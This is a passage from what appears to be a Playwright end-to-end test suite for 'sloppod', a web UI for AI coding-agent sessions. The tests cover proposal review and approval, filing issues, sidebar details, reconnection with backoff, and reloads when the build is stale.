  const put = await page.request.put(`/api/v1/sessions/${id}/review`, { data: { review: 'required' } });
  expect(put.status()).toBe(200);
  await finishTurn(page);
  await page.getByTestId('proposal-card').getByRole('button', { name: 'Review' }).click();

  const history = page.getByTestId('review-history');
  await expect(page.getByTestId('review-round')).toHaveCount(0);
  await history.getByText('Review by Codex').click();
  const rounds = history.getByTestId('review-round');
  await expect(rounds).toHaveCount(2);
  await expect(rounds.first()).toContainText('Changes requested');
  await expect(rounds.first().getByTestId('review-finding')).toHaveCount(2);
  await expect(rounds.first()).toContainText('ui/src/lib/acp/connection.ts:12');
  await expect(rounds.first().getByTestId('review-finding').first()).toContainText(/^1\.1\s*p1/);
  await expect(rounds.first()).toContainText('The backoff never resets');
  await expect(rounds.first()).toContainText('Fix: Reset the attempt counter');
  await expect(rounds.last()).toContainText('Resolved since the last round: 1.1, 1.2');
  await expect(rounds.last()).toContainText('Passed');
  await expect(rounds.last()).toContainText('Reset it after a successful session/load.');
  await expect(history.getByRole('link', { name: 'Open the review session' })).toHaveAttribute('href', /^\/sessions\/[0-9a-f-]+$/);

  // A review session opens like any other, but the session list doesn't take it in.
  await history.getByRole('link', { name: 'Open the review session' }).click();
  await expect(page.getByRole('heading', { level: 1 })).toContainText('Review:');
  await expect(page.getByRole('navigation', { name: 'Sessions' }).getByText('Review:')).toHaveCount(0);
});

test('a proposal no review covers says so above its review', async ({ page }) => {
  const id = await createSession(page, 'Propose a reviewed PR past the review cap for sloppod');
  const put = await page.request.put(`/api/v1/sessions/${id}/review`, { data: { review: 'required' } });
  expect(put.status()).toBe(200);
  await finishTurn(page);
  await page.getByTestId('proposal-card').getByRole('button', { name: 'Review' }).click();
  const dialog = page.getByRole('dialog');
  await expect(dialog.getByTestId('review-skipped')).toContainText('No review covers this version');
  // The earlier rounds are still there, below it.
  await expect(dialog.getByTestId('review-history')).toBeVisible();
});

test('a reviewed proposal has no warning that it went unreviewed', async ({ page }) => {
  const id = await createSession(page, 'Propose a reviewed PR for sloppod');
  const put = await page.request.put(`/api/v1/sessions/${id}/review`, { data: { review: 'required' } });
  expect(put.status()).toBe(200);
  await finishTurn(page);
  await page.getByTestId('proposal-card').getByRole('button', { name: 'Review' }).click();
  const dialog = page.getByRole('dialog');
  await expect(dialog.getByTestId('review-history')).toBeVisible();
  await expect(dialog.getByTestId('review-skipped')).toHaveCount(0);
});

test('an open proposal follows a decision made elsewhere', async ({ page }) => {
  const id = await createSession(page, 'Propose something for sloppod I will approve elsewhere');
  await finishTurn(page);
  await page.getByTestId('proposal-card').getByRole('button', { name: 'Review' }).click();
  await expect(page.getByRole('button', { name: 'Open PR', exact: true })).toBeVisible();

  const proposals: { id: string }[] = await (await page.request.get(`/api/v1/proposals?session=${id}`)).json();
  const approved = await page.request.post(`/api/v1/proposals/${proposals[0].id}/approve`, { data: {} });
  expect(approved.status()).toBe(200);

  await expect(page.getByRole('button', { name: 'Open PR', exact: true })).toBeHidden();
  await expect(page.getByTestId('proposal-result')).toBeVisible();
  await expect(page.getByRole('button', { name: 'Done' })).toBeVisible();
});

test('retries loading a session that failed to load', async ({ page }) => {
  const sessions: { id: string; title: string }[] = await (await page.request.get('/api/v1/sessions')).json();
  const session = sessions.find((candidate) => candidate.title === 'Park and wake')!;
  // Every load fails until the test lets them through: the session loads more than once (#423), and the error has to
  // stay up for as long as the test looks at it.
  let failing = true;
  await page.route(`**/api/v1/sessions/${session.id}`, (route) =>
    failing ? route.fulfill({ status: 500, json: { error: { code: 'internal', message: 'database unavailable' } } }) : route.fallback(),
  );
  await page.goto(`/sessions/${session.id}`);
  await expect(page.getByTestId('load-error')).toContainText('database unavailable');
  failing = false;
  await expect(page.getByTestId('load-error')).toBeHidden();
  await expect(page.getByRole('heading', { level: 1 })).toHaveText('Park and wake');
});

test('a load that fails after a newer one succeeded shows no error', async ({ page }) => {
  const sessions: { id: string; title: string }[] = await (await page.request.get('/api/v1/sessions')).json();
  const session = sessions.find((candidate) => candidate.title === 'Park and wake')!;
  // The first load hangs until the session has loaded by other means (the refresh after `session/load`), then fails.
  let calls = 0;
  let release!: () => void;
  const held = new Promise<void>((resolve) => (release = resolve));
  let failed!: () => void;
  const answered = new Promise<void>((resolve) => (failed = resolve));
  await page.route(`**/api/v1/sessions/${session.id}`, async (route) => {
    if (calls++ > 0) return route.fallback();
    await held;
    await route.fulfill({ status: 500, json: { error: { code: 'internal', message: 'database unavailable' } } });
    failed();
  });
  await page.goto(`/sessions/${session.id}`);
  await expect(page.getByRole('heading', { level: 1 })).toHaveText('Park and wake');
  await expect.poll(() => calls).toBeGreaterThan(1);
  release();
  await answered;
  // Long enough for the failure to have been handled; unhandled, its error would show for about a second.
  await page.evaluate(() => new Promise((resolve) => setTimeout(resolve, 300)));
  // Not retried: the error does go away by itself, after its retry.
  expect(await page.getByTestId('load-error').count()).toBe(0);
});

test('rejects a proposal with a reason', async ({ page }) => {
  await createSession(page, 'Propose something for sloppod I will reject');
  await finishTurn(page);

  await page.getByTestId('proposal-card').getByRole('button', { name: 'Review' }).click();
  await page.getByRole('button', { name: 'Reject…' }).click();
  await page.getByRole('textbox', { name: 'Reason (optional)' }).fill('Not now');
  await page.getByRole('button', { name: 'Reject', exact: true }).click();

  await expect(page.getByTestId('proposal-detail')).toBeHidden();
  await expect(page.getByTestId('system-notice')).toContainText('Your proposal was rejected: Not now');
});

test('files issues, leaving one out and editing another', async ({ page }) => {
  const id = await createSession(page, 'File issues for sloppod');
  const card = page.getByTestId('proposal-card');
  await expect(card).toHaveAttribute('data-kind', 'github.issue.create');
  await card.getByRole('button', { name: 'Review' }).click();

  const drafts = page.getByTestId('issue-draft');
  await expect(drafts).toHaveCount(3);
  await expect(drafts.nth(1)).toContainText('enforcement');
  // Where filing it puts it in the work graph (#611) shows, since approving it approves that too.
  await expect(drafts.nth(1).getByTestId('issue-work')).toContainText('Linked from 0192f000-0000-7000-8000-0000000000aa, which it completes');
  await expect(drafts.nth(0).getByTestId('issue-work')).toHaveCount(0);
  // Labels are the agent's until the reviewer edits, which is when they become changeable (#108).
  await expect(drafts.nth(1).getByTestId('issue-labels')).toHaveCount(0);
  await drafts.nth(2).getByRole('checkbox', { name: 'File this issue' }).click();
  await page.getByRole('button', { name: 'Edit', exact: true }).click();
  await drafts.nth(0).getByRole('textbox', { name: 'Issue title' }).fill('Steer at the next tool boundary');
  const labels = drafts.nth(1).getByTestId('issue-labels');
  await labels.getByRole('button', { name: 'Remove label enforcement' }).click();
  await expect(labels.getByText('enforcement')).toHaveCount(0);
  await drafts.nth(1).getByRole('textbox', { name: 'Add a label' }).fill('priority');
  await drafts.nth(1).getByRole('button', { name: 'Add' }).click();
  await expect(labels.getByText('priority')).toBeVisible();
  // The same label twice is one label.
  await drafts.nth(1).getByRole('textbox', { name: 'Add a label' }).fill('priority');
  await drafts.nth(1).getByRole('button', { name: 'Add' }).click();
  await expect(labels.getByText('priority')).toHaveCount(1);
  await page.getByRole('button', { name: 'File 2 issues' }).click();

  await expect(page.getByTestId('proposal-detail')).toBeHidden();
  await expect(page.getByTestId('system-notice')).toContainText(/issues\/\d+, https/);
  const proposals: Proposal[] = await (await page.request.get(`/api/v1/proposals?session=${id}`)).json();
  const filed = proposals.find((p) => p.kind === 'github.issue.create')!;
  expect(filed.status).toBe('executed');
  expect((filed.payload.issues as { title: string }[]).map((issue) => issue.title)).toEqual([
    'Steer at the next tool boundary',
    'Fail fast on blocked egress',
  ]);
  expect((filed.payload.issues as { labels: string[] }[]).map((issue) => issue.labels)).toEqual([
    ['dogfood'],
    ['dogfood', 'priority'],
  ]);
  expect((filed.payload.issues as { work?: { item: string } }[])[1].work?.item).toBe('0192f000-0000-7000-8000-0000000000aa');
});

test('the sidebar does not scroll sideways', async ({ page }) => {
  await createSession(page, 'Just chat for now');
  const sidebar = page.getByTestId('sidebar');
  // The nav fills the sidebar's content box, so there's nothing to scroll sideways (#292).
  await expect
    .poll(async () => sidebar.evaluate((nav) => nav.parentElement!.scrollWidth <= nav.parentElement!.clientWidth))
    .toBe(true);
});

test('the right sidebar stays up beside the chat, and folds away', async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  const id = await createSession(page, 'Give me a long answer in sloppod');
  const panel = page.getByTestId('side-panel');
  // Open with nothing waiting, so the chat doesn't move when something does.
  await expect(panel).toBeVisible();
  await expect(panel.getByRole('heading', { name: 'Nothing waiting on you' })).toBeVisible();
  await expect(panel.getByTestId('work-done-empty')).toBeVisible();
  const chat = page.getByTestId('transcript-scroller');
  const width = (await chat.boundingBox())!.width;
  await page.request.post(`/_mock/highlight?session=${id}&text=Look%20here`);
  await expect(panel.getByTestId('highlight-item')).toBeVisible();
  expect((await chat.boundingBox())!.width).toBe(width);

  await panel.getByRole('button', { name: 'Close the sidebar' }).click();
  await expect(panel).toBeHidden();
  // What waits shows under the chat meanwhile.
  await expect(page.getByTestId('waiting-panel')).toBeVisible();
  const toggle = page.getByRole('button', { name: 'Show details' });
  await expect(toggle).toHaveAttribute('aria-expanded', 'false');
  await toggle.click();
  await expect(panel).toBeVisible();
  await expect(page.getByTestId('waiting-panel')).toBeHidden();
  await expect(page.getByRole('button', { name: 'Hide details' })).toHaveAttribute('aria-expanded', 'true');
});

test('on a narrow screen the sidebar is folded away, and opens over the chat', async ({ page }) => {
  await page.setViewportSize({ width: 600, height: 900 });
  await createSession(page, 'Give me a long answer in sloppod');
  const panel = page.getByTestId('side-panel');
  await expect(panel).toBeHidden();
  await page.getByRole('button', { name: 'Show details' }).click();
  await expect(panel).toBeVisible();
  await expect(panel.getByTestId('work-done-empty')).toBeVisible();
  for (const section of ['session-activity', 'session-info', 'sidebar-actions']) await expect(panel.getByTestId(section)).toBeVisible();
  await panel.getByRole('button', { name: 'Close the sidebar' }).click();
  await expect(panel).toBeHidden();
});

test("the sidebar says what's happening: the plan, the running turn and what's queued", async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  const id = await createSession(page, 'Add backoff to the reconnect logic in sloppod');
  await expect(permissionCard(page)).toBeVisible();
  const activity = page.getByTestId('side-panel').getByTestId('session-activity');
  // The agent's latest plan as it stands, and what the turn is doing now.
  const plan = activity.getByTestId('plan');
  await expect(plan.locator('li')).toHaveCount(4);
  await expect(plan.locator('li[data-status="in_progress"]')).toHaveCount(1);
  await expect(activity.getByTestId('activity-turn')).toBeVisible();
  await expect(activity.getByTestId('activity-doing')).not.toHaveText('');

  // What the agent says it's working on.
  await page.request.post(`/_mock/status?session=${id}&text=${encodeURIComponent('Adding backoff; tests next')}`);
  await expect(activity.getByTestId('activity-status')).toContainText('Adding backoff; tests next');

  // A message sent meanwhile waits behind the turn, and is listed until it's taken back.
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Use 250 ms as the base delay');
  await page.getByRole('button', { name: 'Send' }).click();
  await expect(activity.getByTestId('activity-queued')).toHaveText('Use 250 ms as the base delay');
  await page.getByTestId('queued-message').getByRole('button', { name: 'Remove' }).click();
  await expect(activity.getByTestId('activity-queue')).toBeHidden();

  await finishTurn(page);
  await expect(activity.getByTestId('activity-idle')).toBeVisible();
  await expect(activity.getByTestId('activity-turn')).toBeHidden();
  await expect(plan.locator('li[data-status="completed"]')).toHaveCount(4);
});

test('a running turn with no word from its agent for minutes says so, unless its commands run', async ({ page }) => {
  await page.clock.install();
  await page.setViewportSize({ width: 1920, height: 1000 });
  const id = await createSession(page, 'Add backoff to the reconnect logic in sloppod');
  await finishTurn(page);
  // A turn sent from the composer, whose prompt is still waiting on the agent when it's restarted.
  await page.getByRole('textbox', { name: 'Prompt' }).fill('Add backoff to the reconnect logic in sloppod');
  await page.getByRole('button', { name: 'Send' }).click();
  await expect(permissionCard(page)).toBeVisible();
  const quiet = page.getByTestId('agent-quiet');
  const activity = page.getByTestId('side-panel').getByTestId('session-activity');

  // A few quiet minutes is a model call thinking, or a slow tool: nothing to say yet.
  await page.request.post(`/_mock/quiet?session=${id}&minutes=4.5`);
  await expect(activity.getByTestId('activity-turn')).toBeVisible();
  await expect(quiet).toBeHidden();

  // The page's own clock tells it when the quiet has gone on long enough, with no more word from the runtime.
  await page.clock.fastForward('01:00');
  await expect(quiet).toContainText('No word from the agent for 5 minutes');
  await expect(activity.getByTestId('activity-quiet')).toHaveText('No word from the agent for 5 minutes');
  // The composer's own Stop is the one there is.
  await expect(page.getByRole('button', { name: 'Stop' })).toHaveCount(1);

  // A long command is the agent waiting on it, not gone quiet.
  await page.request.post(`/_mock/quiet?session=${id}&minutes=7&commands=1`);
  await expect(activity.getByTestId('activity-commands')).toBeVisible();
  await expect(quiet).toBeHidden();
  await expect(activity.getByTestId('activity-quiet')).toBeHidden();

  // An agent that has stopped answering may not take a Stop either: restarting it gets the turn going again.
  await page.request.post(`/_mock/quiet?session=${id}&minutes=12`);
  // The page's clock is ahead of the mock's by the minute it was moved on, so the count isn't checked here.
  await expect(quiet).toBeVisible();
  await quiet.getByRole('button', { name: 'Restart the agent' }).click();
  await expect(quiet).toBeHidden();
  await expect(phase(page)).toHaveAttribute('data-phase', 'working');
  // Its prompt failed as the link dropped, but the message is kept for the agent's return: not a failed send.
  // Counted once, as a toast that did show would be gone again soon.
  expect(await page.getByText("Couldn't send the prompt").count()).toBe(0);
});

test("the sidebar's details: repository and branch, grants, model and account, agent, review, pod and times", async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  await createSession(page, 'Fix the build in bo0tzz/sloppod');
  await finishTurn(page);
  const info = page.getByTestId('side-panel').getByTestId('session-info');
  await expect(info.getByTestId('info-repo')).toContainText('bo0tzz/sloppod');
  const branch = info.getByTestId('info-branch');
  await expect(branch).toHaveText(/^sloppod\//);
  await expect(branch).toHaveAttribute('href', /^https:\/\/github\.com\/bo0tzz\/sloppod\/tree\/sloppod\/[0-9a-f-]+$/);
  await expect(info.getByTestId('info-grants')).toContainText('the model API');
  await expect(info.getByTestId('info-model')).toContainText("The agent's default");
  // The model grant's first account, which it runs on.
  await expect(info.getByTestId('info-account')).toHaveText('Personal');
  await expect(info.getByTestId('info-agent')).toHaveText('claude-code');
  await expect(info.getByTestId('info-review')).toContainText('Off');
  await expect(info.getByTestId('info-pod')).toContainText('Idle');
  await expect(info.getByTestId('info-created')).toHaveText('just now');
  await expect(info.getByTestId('info-active')).toHaveText('just now');

  // Its grants are managed from here.
  await info.getByRole('button', { name: 'Manage grants' }).click();
  await expect(page.getByTestId('grants')).toBeVisible();
  await page.keyboard.press('Escape');
  await expect(page.getByTestId('grants')).toBeHidden();
  // Review is changed here too.
  await info.getByRole('button', { name: 'Require review by Codex' }).click();
  await expect(info.getByTestId('info-review')).toContainText('Codex reviews its pull requests first');
});

test("the sidebar's details name the endpoint a session's model runs on", async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  const endpoint = await page.request.post('/api/v1/credentials', {
    data: { kind: 'endpoint', name: 'Home lab', secret: 'key', config: { url: 'http://lab:4000', models: 'qwen3-coder' } },
  });
  const { id: credential } = (await endpoint.json()) as { id: string };
  try {
    const id = await createSession(page, 'Fix the build in bo0tzz/sloppod');
    await finishTurn(page);
    const info = page.getByTestId('side-panel').getByTestId('session-info');
    // One of the user's endpoints: the account is the endpoint, not their default Claude account.
    await page.request.post(`/_mock/endpoint-model?session=${id}&model=endpoint:${credential}:qwen3-coder`);
    await expect(info.getByTestId('info-model')).toContainText('qwen3-coder');
    await expect(info.getByTestId('info-account')).toHaveText('Home lab');
    // The operator's LiteLLM proxy, which its grant names by location and no credential of the user's.
    await page.request.post(`/_mock/endpoint-model?session=${id}&model=endpoint:litellm/ai/main:glm-5.2`);
    await expect(info.getByTestId('info-model')).toContainText('glm-5.2');
    await expect(info.getByTestId('info-account')).toHaveText('The proxy at litellm/ai/main');
  } finally {
    await page.request.delete(`/api/v1/credentials/${credential}`);
  }
});

test("the sidebar's actions park and wake the session, and add a repository", async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  await createSession(page, 'Add backoff to the reconnect logic in sloppod');
  await finishTurn(page);
  const actions = page.getByTestId('side-panel').getByTestId('sidebar-actions');
  await expect(actions.getByRole('button', { name: 'Wake' })).toHaveCount(0);
  await actions.getByRole('button', { name: 'Park' }).click();
  await expect(phase(page)).toHaveAttribute('data-phase', 'parked');
  await expect(page.getByTestId('side-panel').getByTestId('info-pod')).toContainText('Parked');
  await expect(actions.getByRole('button', { name: 'Park' })).toHaveCount(0);
  await actions.getByRole('button', { name: 'Wake' }).click();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  await expect(actions.getByRole('button', { name: 'Wake' })).toHaveCount(0);
  await expect(actions.getByRole('button', { name: 'Park' })).toBeVisible();

  await actions.getByRole('button', { name: 'Add repository…' }).click();
  await expect(page.getByTestId('add-repo')).toBeVisible();
  await page.keyboard.press('Escape');
  await expect(page.getByTestId('add-repo')).toBeHidden();
  // The session's own settings moved here from its menu; the lifecycle actions are in both.
  await page.getByRole('button', { name: 'Session actions' }).click();
  await expect(page.getByRole('menuitem', { name: 'Park' })).toBeVisible();
  await expect(page.getByRole('menuitem', { name: 'Add repository…' })).toHaveCount(0);
  await expect(page.getByRole('menuitem', { name: 'Grants' })).toHaveCount(0);
});

test('lists the pull requests and issues a session acted on, with where a pull request stands', async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  const id = await createSession(page, 'Propose a PR for sloppod');
  await finishTurn(page);
  const panel = page.getByTestId('side-panel');
  await expect(panel.getByTestId('work-done-empty')).toBeVisible();
  await panel.getByTestId('proposal-card').getByRole('button', { name: 'Review' }).click();
  await page.getByRole('button', { name: 'Open PR', exact: true }).click();

  const item = panel.getByTestId('work-done-item');
  await expect(item).toHaveCount(1);
  await expect(item.getByTestId('work-done-title')).toHaveText('Reconnect the ACP socket with exponential backoff');
  await expect(item.getByTestId('work-done-did')).toHaveText('opened');
  await expect(item.getByRole('link')).toHaveAttribute('href', /github\.com\/bo0tzz\/sloppod\/pull\/\d+$/);
  await expect(item.getByTestId('work-done-state')).toBeHidden();

  // What the runtime has seen of the pull request is there after a reload.
  const proposals: Proposal[] = await (await page.request.get(`/api/v1/proposals?session=${id}`)).json();
  const { number } = proposals.find((p) => p.kind === 'github.pr.create')!.result as { number: number };
  await page.request.post(`/_mock/pull?repo=bo0tzz/sloppod&number=${number}&state=open&checks=failure&failing=check,lint`);
  await page.reload();
  await expect(item.getByTestId('work-done-state')).toHaveText('Open');
  await expect(item.getByTestId('work-done-checks')).toHaveText('checks failing: check, lint');
});

test('an older answer about the work done does not replace a newer one', async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  const id = await createSession(page, 'Propose a PR for sloppod');
  await finishTurn(page);
  const proposals: Proposal[] = await (await page.request.get(`/api/v1/proposals?session=${id}`)).json();
  const pending = proposals.find((p) => p.kind === 'github.pr.create')!;

  // The load's first request is answered with the history as it was, but only once the proposal has been carried out.
  let requests = 0;
  let release!: () => void;
  const held = new Promise<void>((resolve) => (release = resolve));
  await page.route('**/api/v1/sessions/*/work-done', async (route) => {
    const request = ++requests;
    const response = await route.fetch();
    if (request === 1) await held;
    await route.fulfill({ response });
  });
  await page.reload();
  // The load fetches twice (before and after `session/load`); the first answer is the one that's held.
  await expect.poll(() => requests).toBeGreaterThanOrEqual(2);
  await page.request.post(`/api/v1/proposals/${pending.id}/approve`, { data: {} });
  const panel = page.getByTestId('side-panel');
  await expect(panel.getByTestId('work-done-item')).toHaveCount(1);

  release();
  await page.waitForTimeout(500);
  await expect(panel.getByTestId('work-done-item')).toHaveCount(1);
});

test('files issues, which the work done lists with what was done to them', async ({ page }) => {
  await page.setViewportSize({ width: 1920, height: 1000 });
  await createSession(page, 'File issues for sloppod');
  const panel = page.getByTestId('side-panel');
  await panel.getByTestId('proposal-card').getByRole('button', { name: 'Review' }).click();
  await page.getByRole('button', { name: /^File \d+ issues$/ }).click();
  const items = panel.getByTestId('work-done-item');
  await expect(items).toHaveCount(3);
  await expect(items.first().getByTestId('work-done-did')).toHaveText('filed');
  await expect(items.first().getByRole('link')).toHaveAttribute('href', /github\.com\/bo0tzz\/sloppod\/issues\/\d+$/);
});

async function expectTranscriptOnce(page: Page, prompt: string) {
  await expect(userMessages(page).filter({ hasText: prompt })).toHaveCount(1);
  await expect(agentMessages(page).filter({ hasText: FINAL })).toHaveCount(1);
  await expect(agentMessages(page).filter({ hasText: "I'll start by reading" })).toHaveCount(1);
  await expect.poll(() => toolCallsInTranscript(page)).toBe(5);
  await expect(page.getByTestId('plan')).toHaveCount(1);
}

test('replays the history once after a page reload', async ({ page }) => {
  const prompt = 'Reload me in sloppod';
  await createSession(page, prompt);
  await finishTurn(page);
  await expectTranscriptOnce(page, prompt);

  await page.reload();
  await expectTranscriptOnce(page, prompt);
  await expect(page.getByTestId('proposal-card')).toHaveCount(1);
});

/** A message's text with its runs of white space as one: the actions under a message (an Edit offered or not yet) add only white space. */
const squash = (text: string) => text.replace(/\s+/g, ' ').trim();

/** The chat as it reads, message for message, for comparing what one load's transcript shows with another's. */
async function chatText(page: Page) {
  return {
    user: (await userMessages(page).allTextContents()).map(squash),
    agent: (await agentMessages(page).allTextContents()).map(squash),
    tools: await toolCallsInTranscript(page),
  };
}

test('a reconnect is sent only what it missed', { tag: '@scroll' }, async ({ page }) => {
  const prompt = 'Reconnect me in sloppod';
  await createSession(page, prompt);
  await finishTurn(page);
  await expectTranscriptOnce(page, prompt);
  // Where this view's own copy ends, which the load after the drop says it has (#449).
  const at = Number(await page.locator('[data-testid="transcript"] [data-seq]').last().getAttribute('data-seq'));

  await page.request.delete('/_mock/loads');
  await page.request.post('/_mock/drop?for=3000');
  await expect(page.getByTestId('reconnecting')).toBeVisible();
  // Output while it is away: this is what the reconnect is for, and all it should bring.
  await page.request.post('/_mock/say?text=While%20you%20were%20away.&count=3');
  await expect(page.getByTestId('reconnecting')).toBeHidden({ timeout: 15_000 });
  await expect(page.getByText('While you were away. 2')).toBeVisible();

  const loads = await (await page.request.get('/_mock/loads')).json();
  expect(loads.at(-1)).toMatchObject({ resumed: true, updates: 3, after: at });

  // And what it shows is what a full load of the session shows, message for message — where a UI that joined the
  // updates wrongly would come apart.
  const shown = await chatText(page);
  await page.reload();
  await expect(page.getByText('While you were away. 2')).toBeVisible();
  expect(await chatText(page)).toEqual(shown);
});

test('reconnects after the socket drops without duplicating history', async ({ page }) => {
  const prompt = 'Reconnect me in sloppod';
  await createSession(page, prompt);
  await finishTurn(page);
  await expectTranscriptOnce(page, prompt);

  const response = await page.request.post('/_mock/drop');
  expect((await response.json()).dropped).toBeGreaterThan(0);
  await expect(page.getByRole('button', { name: 'Send' })).toBeVisible();
  await expect(page.getByTestId('reconnecting')).toBeHidden();
  await expectTranscriptOnce(page, prompt);

  // The new connection is live: a second prompt runs a new turn.
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('And once more');
  await box.press('Enter');
  await expect(userMessages(page).filter({ hasText: 'And once more' })).toHaveCount(1);
  await expect(permissionCard(page)).toBeVisible();
});

test('a dropped connection leaves the state unknown, with a way to retry at once', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const sockets: PageSocket[] = [];
  page.on('websocket', (socket) => sockets.push(socket));
  const prompt = 'Say something, the connection will drop';
  await createSession(page, prompt);
  await finishTurn(page);
  const row = page.getByRole('navigation', { name: 'Sessions' }).getByTestId('session-row').filter({ hasText: prompt });
  await expect(phase(page)).toHaveText('Idle');
  await expect(row.getByTestId('phase')).toHaveText('Idle');

  // Down for a while: neither the header nor the sidebar says Idle meanwhile.
  const attemptsBefore = sockets.length;
  await page.request.post('/_mock/drop?for=8000');
  const banner = page.getByTestId('reconnecting');
  await expect(banner).toContainText('Connection lost, reconnecting');
  await expect(phase(page)).toHaveText('Unknown');
  await expect(row.getByTestId('phase')).toHaveText('Unknown');
  await expect(banner.getByRole('button', { name: 'Retry now' })).toBeVisible();

  // The automatic attempts back off (0.5, 1, 2 s…): once three have been refused the next is more than two seconds
  // off. Retrying starts one at once, instead of waiting that out.
  await expect.poll(() => sockets.length).toBeGreaterThanOrEqual(attemptsBefore + 3);
  const attempts = sockets.length;
  await banner.getByRole('button', { name: 'Retry now' }).click();
  await expect.poll(() => sockets.length, { timeout: 1000 }).toBeGreaterThan(attempts);
  // Once the runtime takes a connection, the states are back.
  await expect(banner).toBeHidden({ timeout: 20_000 });
  await expect(phase(page)).toHaveText('Idle');
  await expect(row.getByTestId('phase')).toHaveText('Idle');
});

test('Retry now also tries a session whose load failed on a connection that is up', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const prompt = 'Say something, its load will fail once reconnected';
  await createSession(page, prompt);
  await finishTurn(page);

  const loads: number[] = [];
  page.on('websocket', (socket) =>
    socket.on('framesent', ({ payload }) => {
      if (JSON.parse(String(payload)).method === 'session/load') loads.push(Date.now());
    }),
  );
  // The reconnect comes back up, but the runtime can't read the session: the load fails, and retries back off (1 s, 2 s…).
  await page.request.post('/_mock/fail-loads?for=60000');
  await page.request.post('/_mock/drop');
  const banner = page.getByTestId('reconnecting');
  await expect(banner).toBeVisible();
  await expect.poll(() => loads.length).toBeGreaterThanOrEqual(2);

  // The runtime can read it again, and the next automatic try is about two seconds off: Retry now doesn't wait for it.
  await page.request.post('/_mock/fail-loads?for=0');
  const before = loads.length;
  await banner.getByRole('button', { name: 'Retry now' }).click();
  await expect.poll(() => loads.length, { timeout: 800 }).toBeGreaterThan(before);
  await expect(banner).toBeHidden({ timeout: 3000 });
  await expect(phase(page)).toHaveText('Idle');
});

test('a stopped session says that a message does not start it again', async ({ page }) => {
  const sessions: { id: string; title: string }[] = await (await page.request.get('/api/v1/sessions')).json();
  const stopped = sessions.find((candidate) => candidate.title === 'Summarise the namespace resolution rules')!;
  await page.goto(`/sessions/${stopped.id}`);
  await expect(phase(page)).toHaveAttribute('data-phase', 'stopped');
  await expect(page.getByTestId('composer-hint')).toContainText('does not start it again');
  await expect(page.getByTestId('composer-hint')).toContainText('Start a new session');
});

test('the sidebar shows a redeployed runtime once the connection is back', async ({ page }) => {
  await createSession(page, 'Reconnect me in sloppod');
  await finishTurn(page);
  const build = page.getByTestId('runtime-build');
  await expect(build).toHaveText('sloppod 0.0.1-main.1');

  try {
    await page.request.post('/_mock/build?version=0.0.1-main.2&build=v0.0.2');
    await page.request.post('/_mock/drop');
    await expect(build).toHaveText('sloppod 0.0.1-main.2');
    await expect(build).toHaveAttribute('href', 'https://github.com/bo0tzz/sloppod/releases/tag/v0.0.2');
  } finally {
    await page.request.post('/_mock/build');
  }
});

test('the version says when the page is older than the runtime, and reloads on click', async ({ page }) => {
  // The e2e build is built as `e2e` (the `test:e2e` script's `SLOPPOD_BUILD`), which is not the build the mock reports,
  // so the page is out of step from the start: the version shows the dot, and a click reloads into the new bundle.
  let loads = 0;
  page.on('load', () => loads++);
  /** For each connection the page opened, whether the runtime has answered on it. */
  const answered: boolean[] = [];
  page.on('websocket', (socket) => {
    const index = answered.push(false) - 1;
    socket.on('framereceived', () => (answered[index] = true));
  });
  // The home page is the session list, without the sidebar the version sits in.
  await page.goto('/settings');
  const stale = page.getByTestId('version-stale');
  await expect(stale).toBeVisible();
  await expect(stale).toHaveAttribute('title', 'newer version: reload');
  await expect(page.getByTestId('runtime-build')).toHaveText('sloppod 0.0.1-main.1');

  const before = loads;
  const connections = answered.length;
  await stale.click();
  await expect.poll(() => loads).toBeGreaterThan(before);
  // The reloaded page is connected before the runtime changes: a runtime redeployed before the first connection is
  // read by the page's own first read, not by a reconnect, and that read may already be under way.
  await expect.poll(() => answered.slice(connections).some(Boolean)).toBe(true);

  try {
    // A runtime built from the same build as the page is not a newer one, so the dot goes.
    await page.request.post('/_mock/build?version=0.0.1-main.1&build=e2e');
    await page.request.post('/_mock/drop');
    await expect(page.getByTestId('runtime-build')).toHaveText('sloppod 0.0.1-main.1');
    await expect(stale).toBeHidden();
  } finally {
    await page.request.post('/_mock/build');
  }
});

/** A page's code, as SvelteKit builds it: files a rolling deploy's replica of another build lacks. Not the root layout
 * and error page (0 and 1), which the error page itself needs. */
const ROUTE_CODE = /\/_app\/immutable\/nodes\/([2-9]|\d{2,})\.[^/]*\.js$/;

/** Whether SvelteKit's error page was drawn in any document of the page, from now, however briefly. */
async function errorPage(page: Page) {
  const error = { shown: false };
  await page.exposeFunction('errorPageShown', () => (error.shown = true));
  await page.addInitScript(() => {
    new MutationObserver(() => {
      const shown = document.body?.textContent?.includes('Internal Error');
      if (shown) (window as unknown as { errorPageShown: () => void }).errorPageShown();
    }).observe(document, { childList: true, subtree: true, characterData: true });
  });
  return error;
}

/** How many times the page has been loaded in full, from now: a reload before the first load finished counts too. */
function pageLoads(page: Page) {
  const loads = { count: 0 };
  page.on('request', (request) => {
    if (request.isNavigationRequest() && request.frame() === page.mainFrame()) loads.count++;
  });
  return loads;
}

test('a page whose code a replica lacks reloads once rather than showing the error page', async ({ page }) => {
  // The error page is never drawn, not even in the first document before it reloads.
  const error = await errorPage(page);
  const loads = pageLoads(page);
  // The first load asks a replica of another build for the page's code (its preload and its import), which has none.
  await page.route(ROUTE_CODE, (route) => (loads.count === 1 ? route.fulfill({ status: 404 }) : route.continue()));
  await page.goto('/settings');
  await expect(page.getByTestId('settings-group-defaults-heading')).toBeVisible();
  await expect.poll(() => loads.count).toBe(2);
  expect(error.shown).toBe(false);
});

test('a navigation to a page whose code a replica lacks loads that page in full, once', async ({ page }) => {
  await page.goto('/settings');
  await expect(page.getByTestId('settings-group-defaults-heading')).toBeVisible();
  const loads = pageLoads(page);
  await page.route(ROUTE_CODE, (route) => (loads.count === 0 ? route.fulfill({ status: 404 }) : route.continue()));
  await page.evaluate(() => {
